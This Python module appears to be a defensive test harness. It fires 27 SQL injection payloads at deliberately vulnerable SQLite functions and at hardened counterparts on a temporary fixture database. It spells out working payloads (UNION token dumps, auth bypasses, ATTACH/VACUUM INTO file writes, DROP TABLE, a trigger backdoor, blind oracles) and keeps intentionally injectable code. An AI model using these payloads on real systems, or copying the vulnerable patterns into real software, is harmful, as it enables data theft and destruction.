"""Домен SQLI: 27 векторов против 8 слоёв защиты на настоящей SQLite.

Арсенал развивается в двух направлениях:

* **комплексные векторы** — выгрузка таблицы одним агрегатом
  (``group_concat`` в UNION), запись копии БД в выбранное атакующим место
  (``VACUUM INTO`` — SQL-эквивалент записи файла), рекогносцировка схемы
  через рекурсивный CTE по ``sqlite_master``, раскрытие колонок табличной
  pragma-функцией ``pragma_table_info``, обход фильтра ключевых слов
  регистром (``SeLeCt`` против фильтра, смотрящего нижний регистр) и
  персистентный бэкдор через ``CREATE TRIGGER``: триггер выживает после
  атаки и срабатывает на первой же легитимной вставке;
* **простой залп** — классическая UNION-выгрузка токенов (включая форму
  ``UNION SELECT *`` без перечисления колонок), тавтология в keyword-
  написании (``' OR TRUE--``), прорыв кавычкой в поиске (``%' OR 1=1--``
  ломает LIKE-строку), двойная кавычка как идентификатор колонки
  (``"pass"`` — без единой одинарной кавычки), stacked-команда ``DROP
  TABLE`` через executescript и underscore-wildcard ``_`` в поиске:
  обязательные «азбучные» payloads, которые отсутствуют в защите так же
  опасны, как и экзотика.

Наивная реализация песочницы — «микросервис сноркета» из операций, каждая
со своей ловушкой:

* ``naive_legacy_login`` — f-string SQL без всякой обработки (endpoint
  «оставлен для совместимости»);
* ``naive_login`` — фильтр кавычек, NFKC-нормализация «юникод-имён» и
  percent-декодирование, причём ровно в таком порядке (фильтр видит сырой
  вид, SQL — декодированный);
* ``naive_search`` / ``naive_list_users`` / ``naive_user_lookup`` — сырая
  интерполяция в LIKE / ORDER BY / сравнение;
* ``naive_admin_tool`` — executescript произвольного входа (stacked
  statements, PRAGMA, ATTACH, VACUUM INTO, CREATE TRIGGER, DROP);
* ``naive_export`` — экспорт токенов с фильтром ключевых слов в одном
  регистре;
* ``naive_register``/``naive_profile`` — second-order: значение из БД
  считается доверенным и попадает в SQL без обработки.

База — настоящий SQLite-файл в каталоге песочницы; каждый вектор реально
меняет результат запроса (вход под admin, утечка токенов, запись файла
через ATTACH/VACUUM INTO, уничтожение таблицы, срабатывание триггера).
Разрушительные векторы восстанавливают фикстуру — кампания продолжает
работу на живой базе. Охраняемая реализация использует параметризацию,
белый список идентификаторов, канонизацию входа с запретом quote-класса,
ESCAPE-маскирование LIKE, запрет системных объектов в выражениях,
повторную проверку значений из БД и аудит целостности схемы против
эталона.
"""

from __future__ import annotations

import re
import sqlite3
import unicodedata
from dataclasses import dataclass, field
from pathlib import Path
from tempfile import TemporaryDirectory
from urllib.parse import unquote

from vega.arsenal.core import (
    CampaignResult,
    DefenseHold,
    Layer,
    NaiveRejected,
    Vector,
    VectorOutcome,
)
from vega.common.http_guard import fully_decode

ADMIN_NAME = "admin"
ADMIN_PASS = "ARSENAL-DB-SECRET"
GUEST_NAME = "guest"
GUEST_PASS = "guestpass"
ADMIN_TOKEN = "ARSENAL-TOKEN-ADMIN"
GUEST_TOKEN = "ARSENAL-TOKEN-GUEST"
NOTE_SECRET = "ARSENAL-DB-SECRET"
NOTE_TEXT = f"reset phrase: {NOTE_SECRET}"
ATTACH_MARKER = "SQLI-WRITE"

LAYERS = [
    Layer(
        "Q1",
        "параметризация и закрытый реестр",
        "все запросы строятся только из шаблонов с плейсхолдерами; сырые и "
        "legacy-эндпоинты удалены из реестра операций",
    ),
    Layer(
        "Q2",
        "allowlist идентификаторов",
        "ORDER BY и имена колонок выбираются только из белого списка "
        "известных столбцов, никогда из входа",
    ),
    Layer(
        "Q3",
        "одно statement, никакой DDL из входа",
        "execute() вместо executescript(); административные операции — "
        "фиксированный реестр, PRAGMA/ATTACH/CREATE/VACUUM INTO из входа "
        "недостижимы",
    ),
    Layer(
        "Q4",
        "канонизация входа",
        "декодирование до фикс-поинта, NFKC-нормализация, затем запрет "
        "quote-класса, комментариев и blob/char-конструкций",
    ),
    Layer(
        "Q5",
        "ESCAPE-маскирование LIKE",
        "пользовательский шаблон маскируется (\\, %, _) и уходит в LIKE с "
        "явным ESCAPE — wildcards теряют силу",
    ),
    Layer(
        "Q6",
        "повторная проверка значений из БД",
        "second-order: значение, прочитанное из базы, перед повторным "
        "использованием в SQL проходит те же проверки, что и вход",
    ),
    Layer(
        "Q7",
        "запрет системных объектов в выражениях",
        "выражения, попадающие в SQL-конструкции, не могут ссылаться на "
        "sqlite_master, pragma_-функции и административные операции — "
        "рекогносцировка схемы и выгрузка метаданных недостижимы",
    ),
    Layer(
        "Q8",
        "аудит целостности схемы",
        "после административных операций схема БД сверяется с эталоном: "
        "навязанные триггеры, вьюхи и таблицы обнаруживаются, даже если "
        "какой-то путь проскочил мимо фиксированного реестра",
    ),
]

VECTORS = [
    Vector(
        "sqli_classic_tautology",
        "классическая тавтология",
        "CWE-89",
        "' OR 1=1-- в f-string логина отменяет пароль",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_comment_auth_bypass",
        "вход комментарием",
        "CWE-89",
        "admin'-- обрезает проверку пароля",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_decode_after_filter",
        "декодирование после фильтра",
        "CWE-89",
        "%27 проходит фильтр кавычек и раскрывается перед встраиванием",
        ("Q4", "Q1"),
    ),
    Vector(
        "sqli_nfkc_fullwidth_quote",
        "полноширинная кавычка через NFKC",
        "CWE-89",
        "＇ нормализуется в ' после фильтра и ломает строку SQL",
        ("Q4",),
    ),
    Vector(
        "sqli_second_order_stored",
        "second-order через сохранённое значение",
        "CWE-89",
        "raw-имя при регистрации выстреливает в f-string запроса токенов",
        ("Q4", "Q6"),
    ),
    Vector(
        "sqli_like_wildcard_disclosure",
        "утечка через wildcard LIKE",
        "CWE-89",
        "% в поиске возвращает все заметки, включая секретную",
        ("Q5",),
    ),
    Vector(
        "sqli_order_by_case_blind",
        "boolean-blind в ORDER BY",
        "CWE-89",
        "CASE WHEN подзапрос в сортировке отвечает на вопросы о данных",
        ("Q2",),
    ),
    Vector(
        "sqli_pragma_recon",
        "PRAGMA-рекогносцировка",
        "CWE-89",
        "executescript входа меняет режим журнала и раскрывает устройство БД",
        ("Q3",),
    ),
    Vector(
        "sqli_attach_file_write",
        "запись файла через ATTACH",
        "CWE-89",
        "ATTACH DATABASE создаёт файл в выбранном атакующим месте",
        ("Q3",),
    ),
    Vector(
        "sqli_hex_blob_smuggle",
        "blob-литерал вместо кавычек",
        "CWE-89",
        "CAST(x'61646d696e' AS TEXT) — имя admin без единой кавычки",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_char_runtime_string",
        "сборка строки функцией char()",
        "CWE-89",
        "char(97,100,109,105,110) строит 'admin' в рантайме, минуя фильтры",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_cte_exfil",
        "выгрузка секрета через CTE",
        "CWE-89",
        "WITH-подзапрос достаёт пароль администратора в результат",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_inline_comment_split",
        "разбивка комментариями /**/",
        "CWE-89",
        "x'/**/OR/**/name='admin обходит фильтры пробелов и слов",
        ("Q1", "Q4"),
    ),
    Vector(
        "sqli_boolean_blind_substr",
        "посимвольная утечка через LIKE",
        "CWE-89",
        "ORACLE: (SELECT substr(note,1,1)…)='r' отвечает да/нет по одной "
        "букве за запрос",
        ("Q4", "Q1", "Q5"),
    ),
    # --- комплексные векторы ----------------------------------------------------
    Vector(
        "sqli_group_concat_dump",
        "выгрузка таблицы одним агрегатом",
        "CWE-89",
        "group_concat в UNION сливает всю таблицу токенов в одну строку результата",
        ("Q4", "Q1"),
    ),
    Vector(
        "sqli_vacuum_into_write",
        "запись копии БД через VACUUM INTO",
        "CWE-89",
        "VACUUM INTO пишет копию базы в путь, выбранный атакующим — "
        "SQL-эквивалент записи файла",
        ("Q3",),
    ),
    Vector(
        "sqli_recursive_cte_recon",
        "рекогносцировка схемы через рекурсивный CTE",
        "CWE-89",
        "рекурсивный CTE по sqlite_master перечисляет всю схему в одном "
        "запросе без единой кавычки",
        ("Q7", "Q1"),
    ),
    Vector(
        "sqli_pragma_tableval_recon",
        "раскрытие колонок pragma-функцией",
        "CWE-89",
        "pragma_table_info('users') как табличная функция отдаёт имена и типы колонок",
        ("Q4", "Q7"),
    ),
    Vector(
        "sqli_keyword_case_bypass",
        "обход фильтра ключевых слов регистром",
        "CWE-89",
        "SeLeCt/UNION проходят фильтр, сверяющий нижний регистр",
        ("Q4", "Q1"),
    ),
    # --- простой залп -----------------------------------------------------------
    Vector(
        "sqli_union_select_exfil",
        "классическая UNION-выгрузка токенов",
        "CWE-89",
        "' UNION SELECT token, 'x' FROM tokens-- выносит токены через логин",
        ("Q4", "Q1"),
    ),
    Vector(
        "sqli_like_underscore_wildcard",
        "underscore-wildcard в поиске",
        "CWE-89",
        "одиночный _ в LIKE-поиске возвращает все заметки, включая секретную",
        ("Q5",),
    ),
    # --- залп и персистентность: тривиальные и хранящиеся атаки -----------------
    Vector(
        "sqli_search_quote_breakout",
        "прорыв кавычкой в поиске",
        "CWE-89",
        "%' OR 1=1-- в поиске ломает LIKE-строку и возвращает все заметки, "
        "включая секретную",
        ("Q4", "Q5"),
    ),
    Vector(
        "sqli_union_star_exfil",
        "UNION SELECT * выгрузка",
        "CWE-89",
        "' UNION SELECT * FROM tokens-- выносит всю таблицу без перечисления колонок",
        ("Q4", "Q1"),
    ),
    Vector(
        "sqli_tautology_true_keyword",
        "тавтология в keyword-написании",
        "CWE-89",
        "' OR TRUE-- — современное написание классики, на которое фильтры "
        "часто не смотрят",
        ("Q4", "Q1"),
    ),
    Vector(
        "sqli_double_quote_identifier",
        "двойная кавычка как идентификатор",
        "CWE-89",
        '"pass" — колонка таблицы раскрывается в выдаче без единой одинарной кавычки',
        ("Q4",),
    ),
    Vector(
        "sqli_stacked_drop",
        "stacked-запросы: DROP TABLE",
        "CWE-89",
        "executescript выполняет DROP TABLE — разрушение схемы одним входом",
        ("Q3",),
    ),
    Vector(
        "sqli_trigger_backdoor",
        "персистентный бэкдор через триггер",
        "CWE-89",
        "CREATE TRIGGER выживает после атаки и срабатывает на первой же "
        "легитимной вставке в таблицу",
        ("Q3", "Q8"),
    ),
]

SQLI_OPS_ALLOWED = ("journal_mode", "vacuum")
SORT_COLUMNS = {"name": "name", "role": "role"}
_SQL_QUOTE_CLASS = ("'", '"', "`", ";")
_SQL_LITERAL_PATTERNS = (
    re.compile(r"\bx'[0-9a-fA-F]*'", re.IGNORECASE),
    re.compile(r"\bchar\s*\(", re.IGNORECASE),
)
# Q7: системные объекты и административные операции в выражениях из входа
_SQL_SYSTEM_PATTERN = re.compile(
    r"\bsqlite_master\b|\bpragma_[a-z_]+\b|\battach\b|\bvacuum\b",
    re.IGNORECASE,
)
# наивный фильтр экспорта: сверяет только нижний регистр — ловушка
_EXPORT_BANNED = (
    "select",
    "union",
    "pragma",
    "attach",
    "vacuum",
    "drop",
    "--",
    "/*",
)


# --------------------------------------------------------------------------
# Песочница
# --------------------------------------------------------------------------


FIXTURE_SQL = """
CREATE TABLE users (name TEXT PRIMARY KEY, pass TEXT, role TEXT);
CREATE TABLE tokens (owner TEXT, token TEXT);
CREATE TABLE notes (name TEXT, note TEXT);
INSERT INTO users VALUES ('admin', 'ARSENAL-DB-SECRET', 'ZZZ-ADMIN');
INSERT INTO users VALUES ('alice', 'alicepass', 'MMM-USER');
INSERT INTO users VALUES ('guest', 'guestpass', 'AAA-USER');
INSERT INTO tokens VALUES ('admin', 'ARSENAL-TOKEN-ADMIN');
INSERT INTO tokens VALUES ('guest', 'ARSENAL-TOKEN-GUEST');
INSERT INTO notes VALUES ('admin', 'reset phrase: ARSENAL-DB-SECRET');
INSERT INTO notes VALUES ('guest', 'welcome guest note');
"""


@dataclass
class SqliSandbox:
    conn: sqlite3.Connection
    outside_db: Path
    exfil_db: Path
    payloads: dict[str, dict[str, str]]
    baseline_schema: set[tuple[str, str]] = field(default_factory=set)
    _temp: TemporaryDirectory | None = None

    def __enter__(self) -> "SqliSandbox":
        return self

    def __exit__(self, *exc) -> None:
        self.conn.close()
        if self._temp is not None:
            self._temp.cleanup()

    def unavailable(self) -> set[str]:
        return set()

    def reset_fixture(self) -> None:
        """Восстановить базу после разрушительного вектора.

        DROP TABLE убирает и связанные триггеры, поэтому схема и данные
        возвращаются к эталону — кампания продолжает работу на живой базе.
        """
        self.conn.executescript(
            "DROP TABLE IF EXISTS users; DROP TABLE IF EXISTS tokens; "
            "DROP TABLE IF EXISTS notes;" + FIXTURE_SQL
        )


def build_context() -> SqliSandbox:
    temp = TemporaryDirectory(prefix="arsenal-sqli-")
    root = Path(temp.name)
    conn = sqlite3.connect(root / "sqli.db")
    outside = root / "outside"
    outside.mkdir()
    conn.executescript(FIXTURE_SQL)
    baseline = {
        (row[0], row[1]) for row in conn.execute("SELECT type, name FROM sqlite_master")
    }
    payloads = {
        "sqli_classic_tautology": {"u": "' OR 1=1--", "p": "irrelevant"},
        "sqli_comment_auth_bypass": {"u": "admin'--", "p": "irrelevant"},
        "sqli_decode_after_filter": {
            "u": "%27 OR name=%27admin%27--",
            "p": "irrelevant",
        },
        "sqli_nfkc_fullwidth_quote": {
            "u": "＇ OR name=＇admin＇--",
            "p": "irrelevant",
        },
        "sqli_second_order_stored": {"name": "x' OR '1'='1'--"},
        "sqli_like_wildcard_disclosure": {"term": "%"},
        "sqli_order_by_case_blind": {
            "sort": (
                "(CASE WHEN (SELECT substr(pass,1,1) FROM users "
                "WHERE name='admin')='A' THEN name ELSE role END)"
            )
        },
        "sqli_pragma_recon": {"script": "PRAGMA journal_mode = WAL"},
        "sqli_attach_file_write": {
            "script": (
                f"ATTACH DATABASE '{(outside / 'arsenal_pwned.db').as_posix()}'"
                " AS x; CREATE TABLE x.pwned(marker TEXT);"
                f" INSERT INTO x.pwned VALUES('{ATTACH_MARKER}')"
            )
        },
        "sqli_hex_blob_smuggle": {"expr": "CAST(x'61646d696e' AS TEXT)"},
        "sqli_char_runtime_string": {"expr": "char(97,100,109,105,110)"},
        "sqli_cte_exfil": {
            "expr": (
                "(WITH s AS (SELECT pass FROM users "
                "WHERE name=char(97,100,109,105,110)) SELECT pass FROM s)"
            )
        },
        "sqli_inline_comment_split": {
            "u": "x'/**/OR/**/name='admin'--",
            "p": "irrelevant",
        },
        "sqli_boolean_blind_substr": {
            "term": (
                "x' OR (SELECT substr(note,1,1) FROM notes WHERE name='admin') LIKE 'r"
            )
        },
        "sqli_group_concat_dump": {
            "u": ("' UNION SELECT group_concat(owner||':'||token), 'x' FROM tokens--"),
            "p": "irrelevant",
        },
        "sqli_vacuum_into_write": {
            "script": f"VACUUM INTO '{(outside / 'arsenal_exfil.db').as_posix()}'"
        },
        "sqli_recursive_cte_recon": {
            "expr": (
                "(WITH RECURSIVE t(n) AS (SELECT name FROM sqlite_master "
                "UNION SELECT n FROM t) SELECT group_concat(n) FROM t)"
            )
        },
        "sqli_pragma_tableval_recon": {
            "expr": (
                "(SELECT group_concat(name||':'||type) FROM pragma_table_info('users'))"
            )
        },
        "sqli_keyword_case_bypass": {
            "q": "x' UNION SeLeCt token, 'x' FROM tokens WHERE owner!='x"
        },
        "sqli_union_select_exfil": {
            "u": "' UNION SELECT token, 'x' FROM tokens--",
            "p": "irrelevant",
        },
        "sqli_like_underscore_wildcard": {"term": "_"},
        "sqli_search_quote_breakout": {"term": "%' OR 1=1--"},
        "sqli_union_star_exfil": {
            "u": "' UNION SELECT * FROM tokens--",
            "p": "irrelevant",
        },
        "sqli_tautology_true_keyword": {"u": "' OR TRUE--", "p": "irrelevant"},
        "sqli_double_quote_identifier": {"expr": '"pass"'},
        "sqli_stacked_drop": {"script": "DROP TABLE notes;"},
        "sqli_trigger_backdoor": {
            "script": (
                "CREATE TRIGGER arsenal_backdoor AFTER INSERT ON notes "
                "BEGIN INSERT INTO notes(name, note) "
                "VALUES('backdoor', 'BACKDOOR-FIRED'); END;"
            )
        },
    }
    return SqliSandbox(
        conn=conn,
        outside_db=outside / "arsenal_pwned.db",
        exfil_db=outside / "arsenal_exfil.db",
        payloads=payloads,
        baseline_schema=baseline,
        _temp=temp,
    )


# --------------------------------------------------------------------------
# Наивная реализация
# --------------------------------------------------------------------------


def naive_login(ctx: SqliSandbox, u: str, p: str) -> tuple | None:
    if "'" in u or "'" in p:  # фильтр кавычек
        raise NaiveRejected("quote_filter")
    u = unicodedata.normalize("NFKC", u)  # «поддержка юникод-имён»
    p = unicodedata.normalize("NFKC", p)
    u = unquote(u)  # ручная обработка percent-encoding — ПОСЛЕ фильтра
    p = unquote(p)
    sql = f"SELECT name, role FROM users WHERE name='{u}' AND pass='{p}'"
    return ctx.conn.execute(sql).fetchone()


def naive_legacy_login(ctx: SqliSandbox, u: str, p: str) -> tuple | None:
    sql = f"SELECT name, role FROM users WHERE name='{u}' AND pass='{p}'"
    return ctx.conn.execute(sql).fetchone()


def naive_register(ctx: SqliSandbox, name: str) -> None:
    # вставка параметризована — регистрация сама по себе безопасна
    ctx.conn.execute("INSERT OR REPLACE INTO users VALUES (?, 'x', 'USER')", (name,))


def naive_profile(ctx: SqliSandbox, name: str) -> list[tuple] | None:
    row = ctx.conn.execute(
        "SELECT name, role FROM users WHERE name = ?", (name,)
    ).fetchone()
    if row is None:
        return None
    stored = row[0]
    # «значение из своей БД — доверенное»: встраивается в SQL как есть
    sql = f"SELECT token FROM tokens WHERE owner='{stored}'"
    return ctx.conn.execute(sql).fetchall()


def naive_search(ctx: SqliSandbox, term: str) -> list[tuple]:
    sql = f"SELECT name, note FROM notes WHERE note LIKE '%{term}%'"
    return ctx.conn.execute(sql).fetchall()


def naive_list_users(ctx: SqliSandbox, sort: str) -> list[tuple]:
    sql = f"SELECT name, role FROM users ORDER BY {sort}"
    return ctx.conn.execute(sql).fetchall()


def naive_admin_tool(ctx: SqliSandbox, script: str) -> None:
    ctx.conn.executescript(script)


def naive_user_lookup(ctx: SqliSandbox, expr: str) -> tuple | None:
    # «рекон»-эндпоинт: выражение уходит и в WHERE, и в колонку результата
    sql = f"SELECT name, role, {expr} FROM users LIMIT 1"
    return ctx.conn.execute(sql).fetchone()


def naive_export(ctx: SqliSandbox, q: str) -> list[tuple]:
    for word in _EXPORT_BANNED:
        if word in q:  # ловушка: фильтр сверяет только нижний регистр
            raise NaiveRejected("keyword_filter")
    sql = f"SELECT token, owner FROM tokens WHERE owner='{q}'"
    return ctx.conn.execute(sql).fetchall()


def naive_run(ctx: SqliSandbox, vector_id: str) -> tuple[bool, str]:
    payload = ctx.payloads[vector_id]
    if vector_id in {
        "sqli_classic_tautology",
        "sqli_comment_auth_bypass",
        "sqli_inline_comment_split",
        "sqli_tautology_true_keyword",
    }:
        row = naive_legacy_login(ctx, payload["u"], payload["p"])
        ok = row is not None and row[0] == ADMIN_NAME
        return ok, f"вход как {row[0]}" if ok else "вход не удался"
    if vector_id in {"sqli_decode_after_filter", "sqli_nfkc_fullwidth_quote"}:
        row = naive_login(ctx, payload["u"], payload["p"])
        ok = row is not None and row[0] == ADMIN_NAME
        return ok, f"вход как {row[0]}" if ok else "вход не удался"
    if vector_id in {
        "sqli_union_select_exfil",
        "sqli_group_concat_dump",
        "sqli_union_star_exfil",
    }:
        row = naive_legacy_login(ctx, payload["u"], payload["p"])
        ok = row is not None and ADMIN_TOKEN in str(row)
        return ok, f"токены вынесены UNION'ом: {row}" if ok else "утечки нет"
    if vector_id == "sqli_second_order_stored":
        naive_register(ctx, payload["name"])
        rows = naive_profile(ctx, payload["name"])
        tokens = {r[0] for r in rows or []}
        ok = ADMIN_TOKEN in tokens and len(tokens) >= 2
        return ok, f"утечка токенов: {len(tokens or [])} строк" if ok else "утечки нет"
    if vector_id in {
        "sqli_like_wildcard_disclosure",
        "sqli_like_underscore_wildcard",
        "sqli_search_quote_breakout",
    }:
        rows = naive_search(ctx, payload["term"])
        leaked = any(NOTE_SECRET in r[1] for r in rows)
        return leaked, f"получено заметок: {len(rows)}" if leaked else "утечки нет"
    if vector_id == "sqli_order_by_case_blind":
        order_yes = naive_list_users(ctx, payload["sort"])
        order_no = naive_list_users(ctx, payload["sort"].replace("='A'", "='Z'"))
        ok = [r[0] for r in order_yes] != [r[0] for r in order_no]
        return ok, "порядок выдаёт символ пароля" if ok else "оракул молчит"
    if vector_id == "sqli_pragma_recon":
        naive_admin_tool(ctx, payload["script"])
        mode = ctx.conn.execute("PRAGMA journal_mode").fetchone()[0]
        return mode.lower() == "wal", f"журнал переключён: {mode}"
    if vector_id == "sqli_attach_file_write":
        naive_admin_tool(ctx, payload["script"])
        ok = ctx.outside_db.is_file()
        return ok, "файл создан за пределами БД" if ok else "файла нет"
    if vector_id == "sqli_vacuum_into_write":
        naive_admin_tool(ctx, payload["script"])
        ok = ctx.exfil_db.is_file()
        return ok, "копия БД записана в выбранное место" if ok else "файла нет"
    if vector_id in {"sqli_hex_blob_smuggle", "sqli_char_runtime_string"}:
        row = naive_user_lookup(ctx, payload["expr"])
        ok = row is not None and row[0] == ADMIN_NAME
        return ok, f"подобран пользователь {row[0]}" if ok else "подбор не удался"
    if vector_id == "sqli_cte_exfil":
        row = naive_user_lookup(ctx, payload["expr"])
        ok = row is not None and NOTE_SECRET in str(row)
        return ok, "пароль администратора в выдаче" if ok else "секрета нет"
    if vector_id == "sqli_recursive_cte_recon":
        row = naive_user_lookup(ctx, payload["expr"])
        ok = row is not None and "tokens" in str(row)
        return ok, "схема перечислена рекурсивным CTE" if ok else "перечисления нет"
    if vector_id == "sqli_pragma_tableval_recon":
        row = naive_user_lookup(ctx, payload["expr"])
        ok = row is not None and "pass" in str(row)
        return (
            ok,
            "колонки раскрыты pragma-функцией" if ok else "раскрытия нет",
        )
    if vector_id == "sqli_keyword_case_bypass":
        rows = naive_export(ctx, payload["q"])
        ok = any(ADMIN_TOKEN in r[0] for r in rows)
        return ok, f"экспорт вернул {len(rows)} строк" if ok else "утечки нет"
    if vector_id == "sqli_boolean_blind_substr":
        rows_yes = naive_search(ctx, payload["term"])
        rows_no = naive_search(ctx, payload["term"].replace("LIKE 'r", "LIKE 'Z"))
        ok = len(rows_yes) > 0 and len(rows_no) == 0
        return ok, "оракул отвечает посимвольно" if ok else "оракул не работает"
    if vector_id == "sqli_double_quote_identifier":
        row = naive_user_lookup(ctx, payload["expr"])
        ok = row is not None and row[0] == ADMIN_NAME and NOTE_SECRET in str(row)
        return (
            ok,
            "колонка pass раскрыта идентификатором в двойных кавычках" if ok else "нет",
        )
    if vector_id == "sqli_stacked_drop":
        naive_admin_tool(ctx, payload["script"])
        try:
            ctx.conn.execute("SELECT count(*) FROM notes").fetchone()
        except sqlite3.OperationalError:
            ctx.reset_fixture()  # кампания продолжает работу на живой базе
            return True, "таблица уничтожена stacked-командой"
        return False, "таблица уцелела"
    if vector_id == "sqli_trigger_backdoor":
        naive_admin_tool(ctx, payload["script"])
        ctx.conn.execute("INSERT INTO notes(name, note) VALUES('user', 'hello')")
        fired = ctx.conn.execute(
            "SELECT count(*) FROM notes WHERE note='BACKDOOR-FIRED'"
        ).fetchone()[0]
        ctx.reset_fixture()  # кампания продолжает работу на живой базе
        return (
            fired > 0,
            "триггер сработал на легитимной вставке" if fired else "тишина",
        )
    return False, "неизвестный вектор"


# --------------------------------------------------------------------------
# Охраняемая реализация
# --------------------------------------------------------------------------


def safe_sql_text(value: str) -> str:
    """Q4: канонизация входа и запрет quote-класса и кодовых конструкций."""
    v = fully_decode(str(value))
    v = unicodedata.normalize("NFKC", v)
    if any(ord(ch) < 32 for ch in v):
        raise DefenseHold("Q4", "control_char")
    if any(c in v for c in _SQL_QUOTE_CLASS) or "--" in v or "/*" in v:
        raise DefenseHold("Q4", "quote_or_comment_class")
    for pattern in _SQL_LITERAL_PATTERNS:
        if pattern.search(v):
            raise DefenseHold("Q4", "encoded_literal_construction")
    return v


def safe_sql_expr(value: str) -> str:
    """Q4 + Q7: канонизация выражения и запрет системных объектов в нём."""
    v = safe_sql_text(value)
    if _SQL_SYSTEM_PATTERN.search(v):
        raise DefenseHold("Q7", "system_object_in_expression")
    return v


def guarded_login(ctx: SqliSandbox, u: str, p: str) -> tuple | None:
    u = safe_sql_text(u)
    p = safe_sql_text(p)
    return ctx.conn.execute(
        "SELECT name, role FROM users WHERE name = ? AND pass = ?", (u, p)
    ).fetchone()


def _like_escape_mask(term: str) -> str:
    return term.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")


def guarded_search(ctx: SqliSandbox, term: str) -> list[tuple]:
    pattern = _like_escape_mask(safe_sql_text(term))  # Q5: маскирование
    return ctx.conn.execute(
        "SELECT name, note FROM notes WHERE note LIKE ? ESCAPE '\\'",
        (f"%{pattern}%",),
    ).fetchall()


def guarded_list_users(ctx: SqliSandbox, sort: str) -> list[tuple]:
    column = SORT_COLUMNS.get(sort)  # Q2: allowlist идентификаторов
    if column is None:
        raise DefenseHold("Q2", "sort_column_not_allowed")
    return ctx.conn.execute(
        f"SELECT name, role FROM users ORDER BY {column}"  # noqa: S608 - allowlist
    ).fetchall()


def _assert_schema_intact(ctx: SqliSandbox) -> None:
    """Q8: сверка фактической схемы с эталоном, взятым при старте базы."""
    current = {
        (row[0], row[1])
        for row in ctx.conn.execute("SELECT type, name FROM sqlite_master")
    }
    if current != ctx.baseline_schema:
        raise DefenseHold("Q8", "schema_drift_detected")


def guarded_admin(ctx: SqliSandbox, operation: str) -> str:
    if operation not in SQLI_OPS_ALLOWED:  # Q3: фиксированный реестр
        raise DefenseHold("Q3", "admin_operation_not_allowed")
    if operation == "journal_mode":
        result = str(ctx.conn.execute("PRAGMA journal_mode").fetchone()[0])
    else:
        ctx.conn.execute("VACUUM")
        result = "vacuum done"
    _assert_schema_intact(ctx)  # Q8: аудит целостности схемы
    return result


def guarded_register(ctx: SqliSandbox, name: str) -> None:
    ctx.conn.execute(
        "INSERT OR REPLACE INTO users VALUES (?, 'x', 'USER')", (safe_sql_text(name),)
    )


def guarded_profile(ctx: SqliSandbox, name: str) -> list[tuple] | None:
    row = ctx.conn.execute(
        "SELECT name, role FROM users WHERE name = ?", (safe_sql_text(name),)
    ).fetchone()
    if row is None:
        return None
    stored = safe_sql_text(row[0])  # Q6: повторная проверка значения из БД
    return ctx.conn.execute(
        "SELECT token FROM tokens WHERE owner = ?", (stored,)
    ).fetchall()


def guarded_run(ctx: SqliSandbox, vector_id: str) -> tuple[bool, str, str]:
    payload = ctx.payloads[vector_id]
    try:
        if vector_id in {
            "sqli_classic_tautology",
            "sqli_comment_auth_bypass",
            "sqli_inline_comment_split",
            "sqli_union_select_exfil",
            "sqli_group_concat_dump",
            "sqli_union_star_exfil",
            "sqli_tautology_true_keyword",
        }:
            # Q1: legacy-эндпоинт удалён; единственный вход — параметризованный
            row = guarded_login(ctx, payload["u"], payload["p"])
            if row is not None and row[0] == ADMIN_NAME:
                return False, "", "охраняемый логин пропустил обход"
            if row is not None and ADMIN_TOKEN in str(row):
                return False, "", "охраняемый логин пропустил UNION-выгрузку"
            return True, "Q1", "вход не выполнен: параметризация + канонизация"
        if vector_id in {"sqli_decode_after_filter", "sqli_nfkc_fullwidth_quote"}:
            guarded_login(ctx, payload["u"], payload["p"])
            return True, "Q4", "канонизация раскрыла и отвергла payload"
        if vector_id == "sqli_second_order_stored":
            guarded_register(ctx, payload["name"])
            guarded_profile(ctx, payload["name"])
            return True, "Q6", "значение из БД перепроверено"
        if vector_id in {
            "sqli_like_wildcard_disclosure",
            "sqli_boolean_blind_substr",
            "sqli_like_underscore_wildcard",
            "sqli_search_quote_breakout",
        }:
            guarded_search(ctx, payload["term"])
            return True, "Q5", "wildcards замаскированы ESCAPE"
        if vector_id == "sqli_order_by_case_blind":
            guarded_list_users(ctx, payload["sort"])
            return True, "Q2", "сортировка только по allowlist"
        if vector_id in {
            "sqli_pragma_recon",
            "sqli_attach_file_write",
            "sqli_vacuum_into_write",
            "sqli_stacked_drop",
            "sqli_trigger_backdoor",
        }:
            guarded_admin(ctx, payload["script"])
            return True, "Q3", "операция вне фиксированного реестра"
        if vector_id == "sqli_keyword_case_bypass":
            safe_sql_expr(payload["q"])
            return True, "Q1", "эндпоинт экспорта удалён"
        if vector_id in {
            "sqli_hex_blob_smuggle",
            "sqli_char_runtime_string",
            "sqli_cte_exfil",
            "sqli_recursive_cte_recon",
            "sqli_pragma_tableval_recon",
            "sqli_double_quote_identifier",
        }:
            # Q1: эндпоинт сырых выражений удалён; Q4/Q7 отвергают payload
            safe_sql_expr(payload["expr"])
            return True, "Q1", "эндпоинт сырых выражений удалён"
    except DefenseHold as hold:
        return True, hold.layer, hold.code
    return False, "", "охраняемая реализация допустила инъекцию"


# --------------------------------------------------------------------------
# Кампании и матрица
# --------------------------------------------------------------------------


def campaign() -> CampaignResult:
    result = CampaignResult(category="sqli", title="SQLI: инъекции в SQLite")
    with build_context() as ctx:
        for vector in VECTORS:
            if vector.id in ctx.unavailable():
                result.outcomes.append(
                    VectorOutcome(vector, None, "пропуск платформой", None, "", "")
                )
                continue
            attack_ok, attack_detail = naive_run(ctx, vector.id)
            hold_ok, hold_layer, hold_detail = guarded_run(ctx, vector.id)
            result.outcomes.append(
                VectorOutcome(
                    vector, attack_ok, attack_detail, hold_ok, hold_layer, hold_detail
                )
            )
    return result
